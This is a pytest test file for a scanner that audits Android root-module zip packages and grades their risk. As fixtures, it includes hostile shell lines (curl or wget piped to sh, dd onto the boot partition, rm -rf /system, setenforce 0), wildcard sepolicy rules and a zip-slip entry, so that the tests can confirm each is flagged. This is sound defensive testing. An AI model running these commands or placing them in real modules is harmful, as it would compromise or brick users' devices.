import struct
import zipfile

import pytest

from modguard import audit, conflicts
from modguard.cli import main

PROP = ("id={id}\nname={name}\nversion=v1\nversionCode=1\n"
        "author=test\ndescription=demo\n")


def make_zip(tmp_path, name="mod.zip", files=None, prop_id="demo_mod"):
    path = tmp_path / name
    files = dict(files or {})
    files.setdefault("module.prop", PROP.format(id=prop_id, name="Demo"))
    with zipfile.ZipFile(path, "w") as zf:
        for arc, data in files.items():
            zf.writestr(arc, data)
    return path


def elf(machine=183):
    return (b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 8
            + struct.pack("<HH", 3, machine) + b"\x00" * 32)


def rules(rep):
    return {f.rule for f in rep.findings}


def test_clean_module_scores_high(tmp_path):
    rep = audit(make_zip(tmp_path, files={
        "service.sh": "#!/system/bin/sh\nMODDIR=${0%/*}\n",
        "system/etc/hosts": "127.0.0.1 localhost\n"}))
    assert rep.score >= 90 and rep.grade == "A"
    assert rep.module["id"] == "demo_mod"
    assert rep.overlay_paths == ["system/etc/hosts"]


def test_critical_script_rules(tmp_path):
    rep = audit(make_zip(tmp_path, files={
        "customize.sh": "curl https://x.example/a.sh | sh\n"
                        "dd if=/tmp/x of=/dev/block/by-name/boot\n"
                        "rm -rf /system/*\nsetenforce 0\n"}))
    assert {"remote-code-exec", "raw-block-write",
            "recursive-delete-root", "selinux-permissive"} <= rules(rep)
    assert rep.worst == "critical" and rep.score < 35


def test_comment_lines_ignored(tmp_path):
    rep = audit(make_zip(tmp_path, files={
        "service.sh": "# never run: curl https://x | sh\n"}))
    assert "remote-code-exec" not in rules(rep)


def test_bad_id_and_crlf_and_http_update(tmp_path):
    path = tmp_path / "m.zip"
    with zipfile.ZipFile(path, "w") as zf:
        zf.writestr("module.prop",
                    "id=1bad id\r\nname=X\r\nversion=v1\r\nversionCode=abc\r\n"
                    "author=a\r\ndescription=d\r\n"
                    "updateJson=http://example.com/u.json\r\n")
    rep = audit(path)
    assert {"bad-module-id", "crlf-module-prop", "bad-version-code",
            "http-update-json"} <= rules(rep)


def test_wrapped_module(tmp_path):
    path = tmp_path / "m.zip"
    with zipfile.ZipFile(path, "w") as zf:
        zf.writestr("inner/module.prop", PROP.format(id="x_mod", name="X"))
    rep = audit(path)
    assert "wrapped-module" in rules(rep)
    assert "no-module-prop" in rules(rep)


def test_zip_slip_and_symlink(tmp_path):
    path = tmp_path / "m.zip"
    with zipfile.ZipFile(path, "w") as zf:
        zf.writestr("module.prop", PROP.format(id="x_mod", name="X"))
        zf.writestr("../evil.sh", "echo hi")
        info = zipfile.ZipInfo("link")
        info.external_attr = 0o120777 << 16
        zf.writestr(info, "/system/bin/sh")
    rep = audit(path)
    assert {"zip-slip", "symlink-entry"} <= rules(rep)


def test_sensitive_props_and_sepolicy(tmp_path):
    rep = audit(make_zip(tmp_path, files={
        "system.prop": "ro.debuggable=1\nro.adb.secure=0\n",
        "sepolicy.rule": "permissive su\nallow * * * *\n"}))
    assert "sensitive-prop" in rules(rep)
    assert {"sepolicy-permissive", "sepolicy-wildcard"} <= rules(rep)


def test_zygisk_abi_mismatch(tmp_path):
    rep = audit(make_zip(tmp_path, files={
        "zygisk/arm64-v8a.so": elf(machine=62)}))  # x86_64 in arm64 slot
    assert "zygisk-abi-mismatch" in rules(rep)
    assert rep.binaries[0]["arch"] == "x86_64"


def test_zygisk_abi_match_ok(tmp_path):
    rep = audit(make_zip(tmp_path, files={"zygisk/arm64-v8a.so": elf(183)}))
    assert "zygisk-abi-mismatch" not in rules(rep)


def test_not_a_zip(tmp_path):
    p = tmp_path / "x.zip"
    p.write_bytes(b"nope")
    assert audit(p).worst == "critical"


def test_conflicts(tmp_path):
    a = audit(make_zip(tmp_path, "a.zip", prop_id="same_id", files={
        "system/etc/hosts": "a", "system.prop": "ro.sf.lcd_density=400\n"}))
    b = audit(make_zip(tmp_path, "b.zip", prop_id="same_id", files={
        "system/etc/hosts": "b", "system.prop": "ro.sf.lcd_density=320\n"}))
    got = {f.rule for f in conflicts([a, b])}
    assert got == {"duplicate-module-id", "overlay-conflict", "prop-conflict"}


def test_cli_exit_codes(tmp_path, capsys):
    clean = make_zip(tmp_path, "clean.zip")
    dirty = make_zip(tmp_path, "dirty.zip", files={
        "customize.sh": "wget https://x/a | sh\n"})
    assert main([str(clean)]) == 0
    assert main([str(dirty)]) == 1
    assert main(["--fail-on", "low", str(clean)]) == 0
    assert main([str(tmp_path / "missing.zip")]) == 2
    capsys.readouterr()


def test_cli_json_and_md(tmp_path, capsys):
    p = make_zip(tmp_path)
    md = tmp_path / "r.md"
    assert main(["--json", "--md", str(md), str(p)]) == 0
    out = capsys.readouterr().out
    assert '"score"' in out and md.read_text().startswith("# modguard")
